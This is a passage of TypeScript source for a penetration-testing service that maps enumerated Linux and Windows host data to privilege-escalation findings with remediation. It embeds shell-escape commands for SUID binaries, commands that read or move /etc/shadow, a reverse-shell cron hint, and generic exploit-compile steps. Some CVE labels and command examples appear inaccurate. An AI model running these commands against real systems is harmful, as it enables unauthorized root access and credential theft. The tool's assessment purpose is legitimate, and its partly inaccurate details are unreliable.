/**
 * Privilege Escalation Checker Service
 * A comprehensive post-exploitation tool for ethical hackers
 * to identify privilege escalation paths on Linux and Windows systems.
 * 
 * Port: 3073
 * 
 * WARNING: This tool is for AUTHORIZED penetration testing only.
 * Unauthorized access to computer systems is illegal.
 */

import { serve } from "bun";

// Types
interface Finding {
  id: string;
  title: string;
  severity: "critical" | "high" | "medium" | "low" | "info";
  cvssScore: number;
  category: string;
  description: string;
  exploitationSteps: string[];
  remediation: string;
  mitreId: string;
  mitreTechnique: string;
  references: string[];
}

interface CheckRequest {
  os?: "linux" | "windows";
  hostname?: string;
  userInfo?: {
    username: string;
    uid: number;
    gid: number;
    groups: string[];
    homeDir: string;
    shell: string;
  };
  systemInfo?: {
    kernelVersion?: string;
    osVersion?: string;
    architecture?: string;
    hostname?: string;
  };
  services?: Array<{
    name: string;
    status: string;
    path?: string;
    permissions?: string;
    runAs?: string;
  }>;
  processes?: Array<{
    pid: number;
    name: string;
    user: string;
    command?: string;
  }>;
  files?: Array<{
    path: string;
    permissions: string;
    owner: string;
    group: string;
    size?: number;
  }>;
  networkConfig?: {
    interfaces?: Array<{ name: string; ip: string }>;
    listeningPorts?: Array<{ port: number; protocol: string; process: string }>;
    routes?: string[];
  };
  environmentVariables?: Record<string, string>;
  sudoEntries?: string[];
  cronJobs?: Array<{
    user: string;
    schedule: string;
    command: string;
    path: string;
  }>;
  suidBinaries?: string[];
  capabilities?: Array<{
    binary: string;
    caps: string;
  }>;
  windowsSpecific?: {
    registryKeys?: Array<{ path: string; value: string; permissions: string }>;
    scheduledTasks?: Array<{ name: string; command: string; runAs: string }>;
    uacLevel?: string;
    alwaysInstallElevated?: boolean;
    unquotedPaths?: string[];
    tokenPrivileges?: string[];
    autoLogon?: boolean;
  };
}

// Known CVE Database for Kernel Exploits
const KERNEL_EXPLOITS = [
  {
    cve: "CVE-2016-5195",
    name: "Dirty COW",
    affectedVersions: ["2.6.22", "4.8.3", "4.9"],
    cvss: 7.0,
    description: "Race condition in get_user_pages_write_mode() allows local users to gain write access to read-only memory",
    mitigation: "Upgrade kernel to version > 4.8.3 or apply patch",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2022-0847",
    name: "Dirty Pipe",
    affectedVersions: ["5.8", "5.16.11", "5.15.25", "5.10.102"],
    cvss: 7.8,
    description: "Improper initialization in pipe_write() allows data to be written into page cache, potentially overwriting sensitive files",
    mitigation: "Upgrade kernel to patched version",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-22555",
    name: "Netfilter Heap Overflow",
    affectedVersions: ["5.12", "5.13"],
    cvss: 7.8,
    description: "Heap out-of-bounds write in net/netfilter/x_tables.c can lead to local privilege escalation",
    mitigation: "Disable netfilter or upgrade kernel",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2020-8835",
    name: "Ubuntu OverlayFS",
    affectedVersions: ["5.3", "5.4", "5.5"],
    cvss: 7.8,
    description: "Ubuntu-specific overlayfs vulnerability allowing local privilege escalation",
    mitigation: "Apply Ubuntu security updates",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2019-18634",
    name: "sudo PWFeedback Buffer Overflow",
    affectedVersions: ["1.7", "1.8.25", "1.8.31"],
    cvss: 7.8,
    description: "Buffer overflow when pwfeedback is enabled in sudoers configuration",
    mitigation: "Update sudo to 1.8.31 or later and disable pwfeedback",
    mitreId: "T1548"
  },
  {
    cve: "CVE-2021-4034",
    name: "Polkit pkexec (PwnKit)",
    affectedVersions: ["all versions before 0.105.33"],
    cvss: 7.8,
    description: "pkexec fails to validate argument count, allowing arbitrary code execution as root",
    mitigation: "Update polkit/pkexec to latest version",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-3156",
    name: "Baron Samedit (sudo heap overflow)",
    affectedVersions: ["1.8.2", "1.9.0p1"],
    cvss: 7.8,
    description: "Heap-based buffer overflow in sudo when command arguments are crafted specially",
    mitigation: "Update sudo to 1.9.5p2 or later",
    mitreId: "T1548"
  },
  {
    cve: "CVE-2022-25636",
    name: "Netfilter Use-After-Free",
    affectedVersions: ["5.16", "5.17"],
    cvss: 7.8,
    description: "Use-after-free vulnerability in nf_tables can lead to LPE",
    mitigation: "Upgrade kernel or disable nftables",
    mitreId: "T1068"
  }
];

// GTFOBins - Known exploitable SUID binaries
const GTFOBINS: Record<string, { method: string; example: string }> = {
  vim: { method: "Shell escape via :!sh", example: 'vim -c ":!/bin/sh"' },
  vi: { method: "Shell escape via :!sh", example: 'vi -c ":!/bin/sh"' },
  find: { method: "-exec parameter", example: 'find . -exec /bin/sh \\;' },
  bash: { method: "-p flag for SUID", example: './bash -p' },
  python: { method: "os.system call", example: 'python -c "import os; os.execl(\'/bin/sh\',\'sh\')"' },
  python3: { method: "os.system call", example: 'python3 -c "import os; os.execl(\'/bin/sh\',\'sh\')"' },
  perl: { method: "exec function", example: 'perl -e \'exec \"/bin/sh\"\'' },
  ruby: { method: "exec function", example: 'ruby -e \'exec \"/bin/sh\"\'' },
  lua: { method: "os.execute", example: 'lua -e \'os.execute("/bin/sh")\'' },
  php: { method: "system function", example: 'php -r \'system("/bin/sh");\'' },
  node: { method: "child_process.execSync", example: 'node -e "require(\'child_process\').execSync(\'/bin/sh\', {stdio:[0,1,2]})"' },
  less: { method: "!command escape", example: 'less /etc/passwd then type !sh' },
  more: { method: "!command escape", example: 'more /etc/passwd then type !sh' },
  nano: { method: "^R^X shell escape", example: 'nano then Ctrl+R, Ctrl+X, enter sh' },
  cp: { method: "Overwrite critical files", example: 'cp /etc/shadow /tmp/shadow.bak' },
  mv: { method: "Move critical files", example: 'mv /etc/shadow /tmp/shadow.bak' },
  tar: { method: "--checkpoint-action=exec", example: 'tar --checkpoint-action=exec=/bin/sh cf archive.tar' },
  zip: { method: "-unzip-command option", example: 'zip test.zip . -T --unzip-command="sh -c /bin/sh"' },
  awk: { method: "system() function", example: 'awk \'BEGIN{system("/bin/sh")}\' /dev/null' },
  ed: { method: "!command escape", example: 'ed then type !sh' },
  ftp: { method: "!command escape", example: 'ftp then type !sh' },
  gzip: { method: "--help options with env", example: 'gzip --help-options then use LD_PRELOAD' },
  bzip2: { method: "Similar to gzip", example: 'bzip2 with environment manipulation' },
  zcat: { method: "Environment injection", example: 'zcat with LD_PRELOAD hijacking' },
  base64: { method: "File reading capability", example: 'base64 /etc/shadow for password hash extraction' },
  dmesg: { method: "Information disclosure", example: 'dmesg for kernel info leakage' },
  tcpdump: { method: "-z postrotate-command", example: 'tcpdump -ln -i eth0 -w /dev/null -z ./exploit.sh' },
  nmap: { method: "Interactive mode (--interactive)", example: 'nmap --interactive then !sh' },
  emacs: { method: "M-x shell-command", example: 'emacs -Q --batch --eval=\'(shell "/bin/sh")\'' },
  git: { method: "git config helper", example: 'git config core.pager /bin/sh && git -p help' },
  svn: { method: "External editor abuse", example: 'SVN_SSH="/bin/sh" svn update' },
  strace: { method: "Trace execution", example: 'strace -o /dev/null /bin/sh' },
  socat: { method: "Direct execution", example: 'socat exec:/bin/sh' },
  xargs: { method: "Command execution", example: 'echo /bin/sh | xargs -I{} {}' },
  scp: { method: "ProxyCommand abuse", example: 'scp -S /bin/sh x y' },
  rvim: { method: "Restricted mode bypass", example: 'rvim -c ":python3 import os; os.execl(\'/bin/sh\',\'sh\')"' },
  screen: { method: "Screen session escape", example: 'screen -s /bin/sh' },
  script: { method: "Script recording", example: 'script -q /dev/null' },
  expect: { method: "spawn command", example: 'expect -c "spawn /bin/sh;interact"' },
  make: { method: "Shell variable abuse", example: 'make -s --eval=$\'x:\\n\\t/bin/sh\'' },
  cmake: { method: "CMAKE_COMMAND", example: 'cmake -E env /bin/sh' },
  mail: { method: "!command escape", example: 'mail then !sh' },
  at: { method: "Job scheduling", example: 'echo "/bin/sh" | at now' },
  cron: { method: "Crontab editing", example: 'crontab -e with reverse shell' },
  mount: { method: "Device mounting", example: 'mount -o bind /bin/sh /bin/su' },
  umount: { method: "Device unmounting", example: 'umount with custom helpers' },
  chfn: { method: "GECOS field injection", example: 'chfn -f "hacker" ; newgrp hacker' },
  chsh: { method: "Shell change", example: 'chsh -s /bin/sh root' },
  passwd: { method: "Password modification", example: 'passwd root to reset password' },
  su: { method: "User switching", example: 'su - root if no password required' },
  sudo: { method: "Privilege escalation", example: 'sudo -l to check allowed commands' },
  env: { method: "Environment inspection", example: 'env to find useful variables' },
  nice: { method: "Priority adjustment", example: 'nice -n -20 /bin/sh' },
  time: { method: "Command timing", example: 'time /bin/sh' },
  timeout: { method: "Timeout wrapper", example: 'timeout 60d /bin/sh' },
  ionice: { method: "IO priority", example: 'ionice -c 3 /bin/sh' },
  nohup: { method: "No hangup execution", example: 'nohup /bin/sh' },
  setarch: { method: "Architecture emulation", example: 'setarch $(uname -m) /bin/R /bin/sh' },
  taskset: { method: "CPU affinity", example: 'taskset 1 /bin/sh' },
  chroot: { method: "Root directory change", example: 'chroot / /bin/sh' },
  ar: { method: "Archive creation", example: 'ar p /path/to/archive.so' },
  busybox: { method: "Multi-call binary", example: 'busybox sh' },
  ash: { method: "Almquist shell", example: 'ash' },
  ksh: { method: "Korn shell", example: 'ksh' },
  csh: { method: "C shell", example: 'csh' },
  tcsh: { method: "Tenex C shell", example: 'tcsh' },
  zsh: { method: "Z shell", example: 'zsh' },
  dash: { method: "Debian Almquist shell", example: 'dash' }
};

// Dangerous Linux Capabilities
const DANGEROUS_CAPABILITIES = [
  { cap: "CAP_SYS_ADMIN", severity: "critical" as const, cvss: 7.8, description: "Allows mounting filesystems, namespace manipulation, device access" },
  { cap: "CAP_SYS_PTRACE", severity: "high" as const, cvss: 7.0, description: "Can trace arbitrary processes including root processes" },
  { cap: "CAP_NET_RAW", severity: "high" as const, cvss: 6.5, description: "Use raw and packet sockets, potential network attacks" },
  { cap: "CAP_NET_ADMIN", severity: "high" as const, cvss: 6.5, description: "Network interface configuration, firewall rules" },
  { cap: "CAP_DAC_OVERRIDE", severity: "high" as const, cvss: 7.0, description: "Bypass all DAC (Discretionary Access Control) checks" },
  { cap: "CAP_DAC_READ_SEARCH", severity: "high" as const, cvss: 6.8, description: "Bypass file read permission and directory search restrictions" },
  { cap: "CAP_SYS_MODULE", severity: "critical" as const, cvss: 8.0, description: "Load and unload kernel modules" },
  { cap: "CAP_SYS_RAWIO", severity: "high" as const, cvss: 7.0, description: "Perform I/O operations and access /dev/port, /dev/mem" },
  { cap: "CAP_SYS_CHROOT", severity: "medium" as const, cvss: 4.5, description: "Use chroot() system call" },
  { cap: "CAP_SETUID", severity: "critical" as const, cvss: 8.0, description: "Set process UID" },
  { cap: "CAP_SETGID", severity: "high" as const, cvss: 7.0, description: "Set process GID" },
  { cap: "CAP_SETPCAP", severity: "high" as const, cvss: 7.0, description: "Modify process capabilities" },
  { cap: "CAP_KILL", severity: "medium" as const, cvss: 4.0, description: "Send signals to any process" },
  { cap: "CAP_SYS_BOOT", severity: "critical" as const, cvss: 7.5, description: "Reboot the system using reboot(LINUX_REBOOT_CMD)" },
  { cap: "CAP_MKNOD", severity: "medium" as const, cvss: 4.5, description: "Create special files using mknod(2)" },
  { cap: "CAP_FSETID", severity: "low" as const, cvss: 3.0, description: "Don't clear setuid/setgid bits when modifying files" },
  { cap: "CAP_FOWNER", severity: "medium" as const, cvss: 4.0, description: "Bypass permission checks on operations owned by same UID" },
  { cap: "CAP_IPC_LOCK", severity: "low" as const, cvss: 2.5, description: "Lock memory and unlock shared memory segments" },
  { cap: "CAP_IPC_OWNER", severity: "medium" as const, cvss: 4.0, description: "Bypass IPC ownership checks" },
  { cap: "CAP_SYSLOG", severity: "medium" as const, cvss: 4.5, description: "Perform privileged syslog(2) operations" },
  { cap: "CAP_WAKE_ALARM", severity: "low" as const, cvss: 2.0, description: "Trigger something that wakes up the system" },
  { cap: "CAP_BLOCK_SUSPEND", severity: "low" as const, cvss: 2.0, description: "Allow blocking system suspend" },
  { cap: "CAP_LEASE", severity: "low" as const, cvss: 2.5, description: "Establish leases on arbitrary files" },
  { cap: "CAP_AUDIT_WRITE", severity: "low" as const, cvss: 2.0, description: "Write records to kernel auditing log" },
  { cap: "CAP_AUDIT_CONTROL", severity: "high" as const, cvss: 6.0, description: "Enable/disable kernel audit messages" },
  { cap: "CAP_MAC_ADMIN", severity: "high" as const, cvss: 6.5, description: "Allow MAC configuration/state changes" },
  { cap: "CAP_MAC_OVERRIDE", severity: "high" as const, cvss: 6.5, description: "Override Mandatory Access Control enforcement" },
  { cap: "CAP_SYS_TIME", severity: "medium" as const, cvss: 4.5, description: "Set system clock" },
  { cap: "CAP_SYS_TTY_CONFIG", severity: "medium" as const, cvss: 4.0, description: "Configure tty devices" },
  { cap: "CAP_LINUX_IMMUTABLE", severity: "medium" as const, cvss: 4.5, description: "Set FS_APPEND_FL and FS_IMMUTABLE_FL inode flags" },
  { cap: "CAP_SYS_PACCT", severity: "medium" as const, cvss: 4.0, description: "Configure process accounting" },
  { cap: "CAP_PERFMON", severity: "medium" as const, cvss: 4.5, description: "Various perf-related system calls" },
  { cap: "CAP_BPF", severity: "medium" as const, cvss: 4.5, description: "Create BPF maps, load BPF programs" },
  { cap: "CAP_CHECKPOINT_RESTORE", severity: "medium" as const, cvss: 4.5, description: "Checkpoint/restore operations" }
];

// Windows Exploit Database
const WINDOWS_EXPLOITS = [
  {
    cve: "MS10-059",
    name: "Chimichurri (AFD.sys)",
    affectedVersions: ["Windows XP", "Windows Server 2003", "Windows Vista", "Windows 7"],
    cvss: 9.3,
    description: "Vulnerability in AFD.sys could allow elevation of privilege",
    mitreId: "T1068"
  },
  {
    cve: "MS15-051",
    name: "Client CopyImage Win32k",
    affectedVersions: ["Windows XP", "Windows Server 2003", "Windows Vista", "Windows 7", "Windows 8", "Windows 2008"],
    cvss: 7.8,
    description: "Vulnerability in Windows kernel-mode driver could allow privilege escalation",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2019-0836",
    name: "CLFS Elevation of Privilege",
    affectedVersions: ["Windows 10 (1803)", "Windows Server 2016", "Windows Server 2019"],
    cvss: 7.8,
    description: "Common Log File System Driver Elevation of Privilege Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2019-1388",
    name: "Certificate Dialog EoP",
    affectedVersions: ["Windows 10 (1809)", "Windows Server 2019"],
    cvss: 7.5,
    description: "Windows Certificate dialog allows privilege escalation via file save",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2020-0787",
    name: "BITS Elevation of Privilege",
    affectedVersions: ["Windows 10 (1903, 1909)", "Windows Server 1903, 1909"],
    cvss: 7.8,
    description: "Background Intelligent Transfer Service Elevation of Privilege",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-1647",
    name: "Windows Defender Firewall EoP",
    affectedVersions: ["Windows 10", "Windows Server 2016/2019"],
    cvss: 7.8,
    description: "Windows Defender Firewall Remote Code Execution Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-1735",
    name: "Win32k Elevation of Privilege",
    affectedVersions: ["Windows 10 (20H2, 21H1)", "Windows Server v20H2"],
    cvss: 7.8,
    description: "Win32k Elevation of Privilege Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-31956",
    name: "NTFS Elevation of Privilege",
    affectedVersions: ["Windows 10", "Windows Server 2016/2019"],
    cvss: 7.8,
    description: "NTFS Elevation of Privilege Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-36934",
    name: "HiveNightmare (SAM Registry)",
    affectedVersions: ["Windows 10 (1809+)"],
    cvss: 8.8,
    description: "Elevation of Privilege due to overly permissive ACLs on SAM database files",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-40449",
    name: "Win32k Callback Object EoP",
    affectedVersions: ["Windows 10", "Windows Server 2016/2019"],
    cvss: 7.8,
    description: "Win32k Elevation of Privilege Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2021-41379",
    name: "SymLink EoP (InstallerFileTakeOver)",
    affectedVersions: ["Windows 10 (1709+)", "Windows 11"],
    cvss: 7.8,
    description: "Symbolic link attack allowing file overwrite and privilege escalation",
    mitreId: "T1078"
  },
  {
    cve: "CVE-2022-21882",
    name: "Win32k User Callback EoP",
    affectedVersions: ["Windows 10", "Windows Server 2016/2019"],
    cvss: 7.8,
    description: "Win32k Elevation of Privilege Vulnerability (variant of CVE-2021-1735)",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2022-26923",
    name: "Active Directory Domain Services EoP",
    affectedVersions: ["Windows Server 2012 R2+"],
    cvss: 8.8,
    description: "AD Domain Services Elevation of Privilege Vulnerability",
    mitreId: "T1078"
  },
  {
    cve: "CVE-2022-37958",
    name: "Kerberos S4U2Self Elevation",
    affectedVersions: ["Windows 10+", "Windows Server 2016+"],
    cvss: 8.1,
    description: "Kerberos S4U2Self elevation of privilege vulnerability",
    mitreId: "T1558"
  },
  {
    cve: "CVE-2023-21768",
    name: "afd.sys Driver EoP",
    affectedVersions: ["Windows 10 21H2", "Windows 11", "Windows Server 2022"],
    cvss: 7.8,
    description: "Windows AFD.sys Local Privilege Escalation Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2023-23376",
    name: "Common Log File System Driver EoP",
    affectedVersions: ["Windows 10 21H2+", "Windows 11", "Windows Server 2022"],
    cvss: 7.8,
    description: "CLFS driver elevation of privilege vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2023-24932",
    name: "Secure Boot Security Feature Bypass",
    affectedVersions: ["Multiple Windows versions"],
    cvss: 7.5,
    description: "Secure Boot security feature bypass vulnerability",
    mitreId: "T1499"
  },
  {
    cve: "CVE-2023-29336",
    name: "Win32k Elevation of Privilege",
    affectedVersions: ["Windows 10 21H2+", "Windows 11", "Windows Server 2022"],
    cvss: 7.8,
    description: "Win32k Elevation of Privilege Vulnerability",
    mitreId: "T1068"
  },
  {
    cve: "CVE-2023-38153",
    name: "Microsoft Message Queue EoP",
    affectedVersions: ["Windows 10+", "Windows Server 2016+"],
    cvss: 7.8,
    description: "Message Queuing Elevation of Privilege Vulnerability",
    mitreId: "T1068"
  }
];

// Potato Family Exploits
const POTATO_EXPLOITS = [
  {
    name: "Hot Potato",
    description: "Combines NBNS spoofing, WPAD, and HTTP/SMB relay to NTLM relay to localhost",
    requirements: ["Network connectivity", "Local service running as SYSTEM"],
    cvss: 8.8,
    mitreId: "T1574"
  },
  {
    name: "Juicy Potato",
    description: "Abuses COM impersonation tokens with configurable CLSID for SYSTEM privileges",
    requirements: ["SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege", "Known CLSID"],
    cvss: 8.8,
    mitreId: "T1134"
  },
  {
    name: "Rotten Potato",
    description: "Original COM-based potato exploit using BITS or DCOM activation",
    requirements: ["SeImpersonatePrivilege", "DCOM enabled"],
    cvss: 8.8,
    mitreId: "T1134"
  },
  {
    name: "PrintSpoofer",
    description: "Abuses Print Spooler service to impersonate printers and gain SYSTEM",
    requirements: ["SeImpersonatePrivilege", "Print Spooler running"],
    cvss: 8.8,
    mitreId: "T1134"
  },
  {
    name: "God Potato",
    description: "Abuses token privileges and DCOM to achieve SYSTEM without known CLSID",
    requirements: ["SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege"],
    cvss: 8.8,
    mitreId: "T1134"
  },
  {
    name: "Sweet Potato",
    description: "Uses UAC auto-elevation through DCOM object instantiation",
    requirements: ["Admin account", "UAC enabled"],
    cvss: 7.5,
    mitreId: "T1548"
  },
  {
    name: "LonelyPotato",
    description: "Variant that works without SeImpersonatePrivilege in some scenarios",
    requirements: ["Specific Windows builds", "Network conditions"],
    cvss: 7.8,
    mitreId: "T1134"
  },
  {
    name: "DCOM Potatoes",
    description: "Generic class of exploits abusing various DCOM objects",
    requirements: ["SeImpersonatePrivilege", "Available DCOM objects"],
    cvss: 8.0,
    mitreId: "T1134"
  }
];

// DLL Hijacking Common Targets
const DLL_HIJACK_TARGETS = [
  { application: "Adobe Reader", dlls: ["icuin36.dll", "sqlite3.dll"], paths: ["C:\\Program Files\\Adobe\\*"] },
  { application: "Office", dlls: ["msvcr71.dll", "msvcr100.dll"], paths: ["C:\\Program Files\\Microsoft Office\\*"] },
  { application: "Internet Explorer", dlls: ["ieframe.dll", "iertutil.dll"], paths: ["C:\\Program Files\\Internet Explorer\\*"] },
  { application: "SQL Server", dlls: ["sqlservr.dll", "xplog70.dll"], paths: ["C:\\Program Files\\Microsoft SQL Server\\*"] },
  { application: "VMware Tools", dlls: ["vmtools.dll", "VMDRVDLL.dll"], paths: ["C:\\Program Files\\VMware\\*"] },
  { application: "Citrix", dlls: ["wfshell.dll", "cpoc.dll"], paths: ["C:\\Program Files\\Citrix\\*"] },
  { application: "Putty", dlls: ["puttygen.dll", "psftp.dll"], paths: ["C:\\Program Files\\PuTTY\\*"] },
  { application: "WinRAR", dlls: ["unrar.dll", "rar.dll"], paths: ["C:\\Program Files\\WinRAR\\*"] },
  { application: "7-Zip", dlls: ["7z.dll", "7zCon.sfx"], paths: ["C:\\Program Files\\7-Zip\\*"] },
  { application: "Python", dlls: ["python27.dll", "pythoncom37.dll"], paths: ["C:\\Python*\\*"] },
  { application: "Java/JRE", dlls: ["msvcr100.dll", "jvm.dll"], paths: ["C:\\Program Files\\Java\\*"] },
  { application: "TeamViewer", dlls: ["TVW32.dll", "TeamViewer_Resource.dll"], paths: ["C:\\Program Files\\TeamViewer\\*"] },
  { application: "Skype", dlls: ["skype_dll.dll", "shared_xml.dll"], paths: ["C:\\Program Files\\Skype\\*"] },
  { application: "Dropbox", dlls: ["dbxsvc.dll", "dbxshell.dll"], paths: ["C:\\Program Files\\Dropbox\\*"] },
  { application: "OneDrive", dlls: ["Groove.dll", "onedrive.dll"], paths: ["C:\\Program Files\\Microsoft OneDrive\\*"] }
];

// Generate unique ID
function generateId(): string {
  return `PRIV-${Date.now().toString(36)}-${Math.random().toString(36).substr(2, 9)}`;
}

// Parse kernel version for comparison
function parseKernelVersion(version: string): { major: number; minor: number; patch: number } | null {
  const match = version.match(/(\d+)\.(\d+)\.?(\d+)?/);
  if (!match) return null;
  return {
    major: parseInt(match[1]),
    minor: parseInt(match[2]),
    patch: match[3] ? parseInt(match[3]) : 0
  };
}

// Check if version is within vulnerable range
function isVersionVulnerable(currentVersion: string, exploit: typeof KERNEL_EXPLOITS[0]): boolean {
  const current = parseKernelVersion(currentVersion);
  if (!current) return false;

  for (const range of exploit.affectedVersions) {
    const parts = range.split(".");
    if (parts.length >= 2) {
      const minMajor = parseInt(parts[0]);
      const minMinor = parseInt(parts[1]);
      
      // Simple check: if current version starts with vulnerable prefix
      if (current.major === minMajor && current.minor === minMinor) {
        return true;
      }
    }
  }
  return false;
}

// Linux Checks
function checkKernelExploits(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const kernelVersion = request.systemInfo?.kernelVersion || "";

  if (!kernelVersion) {
    findings.push({
      id: generateId(),
      title: "Kernel Version Unknown",
      severity: "info",
      cvssScore: 0,
      category: "Linux - Kernel",
      description: "Kernel version not provided. Cannot check for known kernel exploits.",
      exploitationSteps: [],
      remediation: "Provide kernel version information for comprehensive analysis.",
      mitreId: "T1082",
      mitreTechnique: "System Information Discovery",
      references: []
    });
    return findings;
  }

  const parsedVersion = parseKernelVersion(kernelVersion);
  
  for (const exploit of KERNEL_EXPLOITS) {
    if (isVersionVulnerable(kernelVersion, exploit)) {
      findings.push({
        id: generateId(),
        title: `${exploit.name} (${exploit.cve})`,
        severity: exploit.cvss >= 9 ? "critical" : exploit.cvss >= 7 ? "high" : exploit.cvss >= 4 ? "medium" : "low",
        cvssScore: exploit.cvss,
        category: "Linux - Kernel Exploit",
        description: `${exploit.description}\n\nAffected kernel version detected: ${kernelVersion}`,
        exploitationSteps: [
          `1. Identify exact kernel version: uname -a`,
          `2. Search for public exploit for ${exploit.name} (${exploit.cve})`,
          `3. Download and compile exploit code from ExploitDB or GitHub`,
          `4. Compile: gcc exploit.c -o exploit`,
          `5. Run exploit: ./exploit`,
          `6. If successful, verify root access: whoami / id`
        ],
        remediation: exploit.mitigation,
        mitreId: exploit.mitreId,
        mitreTechnique: "Exploitation for Privilege Escalation",
        references: [
          `https://cve.mitre.org/cgi-bin/cvename.cgi?name=${exploit.cve}`,
          "https://www.exploit-db.com/",
          "https://github.com/SecWiki/linux-kernel-exploits"
        ]
      });
    }
  }

  // General kernel info finding
  if (parsedVersion) {
    findings.push({
      id: generateId(),
      title: "Kernel Information Gathered",
      severity: "info",
      cvssScore: 0,
      category: "Linux - Kernel",
      description: `Kernel version ${kernelVersion} detected on ${request.systemInfo?.architecture || "unknown"} architecture.`,
      exploitationSteps: [],
      remediation: "Keep kernel updated with latest security patches.",
      mitreId: "T1082",
      mitreTechnique: "System Information Discovery",
      references: []
    });
  }

  return findings;
}

function checkSUIDBinaries(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const suidBinaries = request.suidBinaries || [];

  if (suidBinaries.length === 0) {
    findings.push({
      id: generateId(),
      title: "SUID Binary Enumeration Required",
      severity: "info",
      cvssScore: 0,
      category: "Linux - SUID",
      description: "No SUID binaries provided. Run: find / -perm -4000 -type f 2>/dev/null",
      exploitationSteps: [],
      remediation: "Enumerate SUID binaries for complete assessment.",
      mitreId: "T1082",
      mitreTechnique: "System Information Discovery",
      references: []
    });
    return findings;
  }

  const exploitableBinaries: string[] = [];
  const interestingBinaries: string[] = [];

  for (const binary of suidBinaries) {
    const binaryName = binary.split("/").pop() || binary;
    
    if (GTFOBINS[binaryName]) {
      exploitableBinaries.push(binary);
    } else {
      interestingBinaries.push(binary);
    }
  }

  if (exploitableBinaries.length > 0) {
    findings.push({
      id: generateId(),
      title: "Exploitable SUID Binaries Found",
      severity: "high",
      cvssScore: 7.5,
      category: "Linux - SUID",
      description: `Found ${exploitableBinaries.length} SUID binaries with known GTFOBins exploitation vectors:\n\n${exploitableBinaries.map(b => `- ${b}`).join("\n")}`,
      exploitationSteps: exploitableBinaries.map(b => {
        const binaryName = b.split("/").pop() || b;
        const gtfo = GTFOBINS[binaryName];
        return `For ${b}:\n  Method: ${gtfo.method}\n  Example: ${gtfo.example}`;
      }),
      remediation: [
        "Remove unnecessary SUID bits: chmod -s <binary>",
        "Restrict SUID binary access to authorized users",
        "Implement AppArmor/SELinux profiles",
        "Regular audit of SUID binaries"
      ].join("\n"),
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism",
      references: [
        "https://gtfobins.github.io/",
        "https://book.hacktricks.wiki/en/unix-hardening/privilege-escalation/#suid-sgid"
      ]
    });

    // Individual findings for each exploitable binary
    for (const binary of exploitableBinaries.slice(0, 5)) {
      const binaryName = binary.split("/").pop() || binary;
      const gtfo = GTFOBINS[binaryName];
      
      findings.push({
        id: generateId(),
        title: `SUID Binary: ${binaryName}`,
        severity: "high",
        cvssScore: 7.0,
        category: "Linux - SUID",
        description: `Binary ${binary} has SUID bit set and has known exploitation vector: ${gtfo.method}`,
        exploitationSteps: [
          `1. Verify SUID bit: ls -la ${binary}`,
          `2. Execute exploitation payload: ${gtfo.example}`,
          `3. Verify privilege escalation: id`
        ],
        remediation: `Remove SUID bit if not required: chmod -s ${binary}`,
        mitreId: "T1548",
        mitreTechnique: "Abuse Elevation Control Mechanism",
        references: [`https://gtfobins.github.io/gtfobins/${binaryName}/`]
      });
    }
  }

  if (interestingBinaries.length > 0) {
    findings.push({
      id: generateId(),
      title: "Additional SUID Binaries (Manual Review)",
      severity: "low",
      cvssScore: 3.0,
      category: "Linux - SUID",
      description: `Found ${interestingBinaries.length} additional SUID binaries requiring manual review:\n\n${interestingBinaries.join("\n")}`,
      exploitationSteps: [
        "Research each binary for potential vulnerabilities",
        "Check source code if available",
        "Look for configuration issues"
      ],
      remediation: "Audit each binary's necessity and SUID requirement.",
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism",
      references: []
    });
  }

  return findings;
}

function checkCapabilities(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const capabilities = request.capabilities || [];

  if (capabilities.length === 0) {
    findings.push({
      id: generateId(),
      title: "Capability Enumeration Required",
      severity: "info",
      cvssScore: 0,
      category: "Linux - Capabilities",
      description: "No capability data provided. Run: getcap -r / 2>/dev/null",
      exploitationSteps: [],
      remediation: "Enumerate capabilities for complete assessment.",
      mitreId: "T1082",
      mitreTechnique: "System Information Discovery",
      references: []
    });
    return findings;
  }

  let dangerousFound = false;

  for (const capEntry of capabilities) {
    const capsList = capEntry.caps.split(",").map(c => c.trim());
    
    for (const cap of capsList) {
      const dangerousCap = DANGEROUS_CAPABILITIES.find(d => d.cap === cap);
      
      if (dangerousCap) {
        dangerousFound = true;
        findings.push({
          id: generateId(),
          title: `Dangerous Capability: ${cap} on ${capEntry.binary}`,
          severity: dangerousCap.severity,
          cvssScore: dangerousCap.cvss,
          category: "Linux - Capabilities",
          description: `Binary ${capEntry.binary} has dangerous capability ${cap}: ${dangerousCap.description}`,
          exploitationSteps: getCapabilityExploitation(cap, capEntry.binary),
          remediation: [
            `Remove capability: setcap -r ${capEntry.binary}`,
            "Evaluate if capability is truly necessary",
            "Consider alternative approaches like sudo rules"
          ].join("\n"),
          mitreId: "T1548",
          mitreTechnique: "Abuse Elevation Control Mechanism",
          references: [
            "https://man7.org/linux/man-pages/man7/capabilities.html",
            "https://book.hacktricks.wiki/en/unix-hardening/privilege-escalation/#linux-capabilities"
          ]
        });
      }
    }
  }

  if (!dangerousFound && capabilities.length > 0) {
    findings.push({
      id: generateId(),
      title: "Capabilities Present (Low Risk)",
      severity: "info",
      cvssScore: 0,
      category: "Linux - Capabilities",
      description: `Found capabilities assigned but none are considered highly dangerous:\n${capabilities.map(c => `- ${c.binary}: ${c.caps}`).join("\n")}`,
